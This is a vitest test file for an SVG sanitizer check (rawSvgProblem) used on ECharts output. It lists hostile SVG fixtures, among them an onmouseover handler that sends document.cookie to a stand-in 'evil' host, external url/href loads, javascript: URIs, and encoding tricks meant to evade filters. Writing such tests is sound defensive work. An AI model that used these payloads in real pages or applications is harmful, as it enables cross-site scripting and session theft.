// D-151 (C3c review Q01-Q04): the raw ECharts SVG check is a quote-aware tokenizer, not whole-string regexes.
import { readdirSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import { rawSvgProblem } from "../src/svg/raw-check.js";

const GOLDEN = join(
  dirname(fileURLToPath(import.meta.url)),
  "..",
  "..",
  "..",
  "tests",
  "golden",
  "render-echarts",
  "svg",
);
const wrap = (inner: string): string => `<svg xmlns="http://www.w3.org/2000/svg">${inner}</svg>`;

describe("rawSvgProblem", () => {
  it("accepts every golden ECharts SVG (CDATA style, &#39; in text, xml:space)", () => {
    const files = readdirSync(GOLDEN).filter((f) => f.endsWith(".svg"));
    expect(files.length).toBeGreaterThan(30);
    for (const f of files)
      expect(rawSvgProblem(readFileSync(join(GOLDEN, f), "utf8")), f).toBeNull();
  });

  it("Q01: a raw '>' inside an attribute value does not hide later attributes", () => {
    for (const bad of [
      `<rect x=">" width="9999" height="9999" onmouseover="fetch('//evil/'+document.cookie)"/>`,
      `<use x=">" href="https://evil/s.svg#a"/>`,
      `<rect x=">" fill="url(https://evil/p.svg#g)"/>`,
      `<rect x='>' fill='url( "https://evil/p.svg#g")'/>`,
      `<use x=">" xlink:href="https://evil/s.svg#a"/>`,
    ]) {
      expect(rawSvgProblem(wrap(bad)), bad).not.toBeNull();
    }
  });

  it("Q01: unquoted values, comments, CDATA outside <style>, PIs and doctypes are rejected", () => {
    for (const bad of [
      "<rect fill=red/>",
      "<rect fill/>",
      "<!-- x -->",
      "<![CDATA[x]]>",
      "<?xml-stylesheet href='https://evil/x.css'?>",
      "<!DOCTYPE svg>",
      "< script>alert(1)</script>",
      "<text>a > b</text>",
      '<rect fill="<"/>',
      '<rect fill="x"',
      '<rect fill="x/>',
      "</g x>",
      '<rect fill="x"stroke="y"/>',
    ]) {
      expect(rawSvgProblem(wrap(bad)), bad).not.toBeNull();
    }
  });

  it("Q01: tags outside the allowlist, event attributes, external href/url and javascript: fail", () => {
    for (const bad of [
      "<script>alert(1)</script>",
      "<svg:script>alert(1)</svg:script>",
      "<foreignObject/>",
      "<image href='#a'/>",
      "<a href='#a'/>",
      '<set attributeName="href" to="javascript:alert(1)"/>',
      '<animate attributeName="xlink:href" to="x"/>',
      '<rect onclick="x()"/>',
      '<rect ONLOAD="x()"/>',
      '<rect xlink:onclick="x()"/>',
      '<use href="https://evil/x#a"/>',
      '<use href=" #a"/>',
      '<rect style="fill:url(https://evil/x)"/>',
      '<rect fill="URL(https://evil/x)"/>',
      '<rect fill="url(#a) url(https://evil/x)"/>',
      '<rect fill="url(&quot;https://evil/x&quot;)"/>',
      '<rect fill="javascript:x"/>',
      '<rect style="fill:u\\72l(https://evil/x)"/>',
      "<rect style=\"background:image-set('https://evil/x')\"/>",
      '<rect style="width:expression(alert(1))"/>',
    ]) {
      expect(rawSvgProblem(wrap(bad)), bad).not.toBeNull();
    }
  });

  it("Q02: character references inside a tag or <style> are rejected (decoded before CSS/URL handling)", () => {
    for (const bad of [
      '<style>@&#x69;mport "https://evil/x.css";</style>',
      '<rect fill="u&#114;l(https://evil/x.svg#p)"/>',
      '<rect fill="java&#x73;cript:x"/>',
      "<style><![CDATA[a{fill:#fff}&#x75;]]></style>",
    ]) {
      expect(rawSvgProblem(wrap(bad)), bad).not.toBeNull();
    }
  });

  it("Q04: an unterminated <style> or a style with markup inside is rejected", () => {
    for (const bad of [
      "<style>@import 'https://evil/x.css';",
      "<style>a{fill:red}",
      "<style><![CDATA[a{fill:red}</style>",
      "<style><![CDATA[a{}]]><![CDATA[@import 'x';]]></style>",
      "<style><g/></style>",
      "<style>@import 'x'</style>",
      "<style>a{fill:url(https://evil/x)}</style>",
      "<style>a{fill:u\\72l(x)}</style>",
    ]) {
      expect(rawSvgProblem(wrap(bad)), bad).not.toBeNull();
    }
  });

  it("Q03: text and inert markup that merely looks dangerous is accepted", () => {
    for (const ok of [
      "<text>javascript:node one=1 href=x url(y) &lt;script&gt; &#39;q&#39; &amp;</text>",
      '<rect fill="url(#g)" x=">"/><use href="#a"/><use xlink:href="#b"/>',
      "<style ><![CDATA[\n.p0-cls-0:hover {\ncursor:pointer;\n}\n]]></style>",
      "<style>.p0-cls-0{cursor:pointer;}</style>",
      '<text xml:space="preserve" style="font-family:Inter, system-ui;">a</text>',
      "<g\n  transform='translate(1 2)'\n></g>",
    ]) {
      expect(rawSvgProblem(wrap(ok)), ok).toBeNull();
    }
  });
});
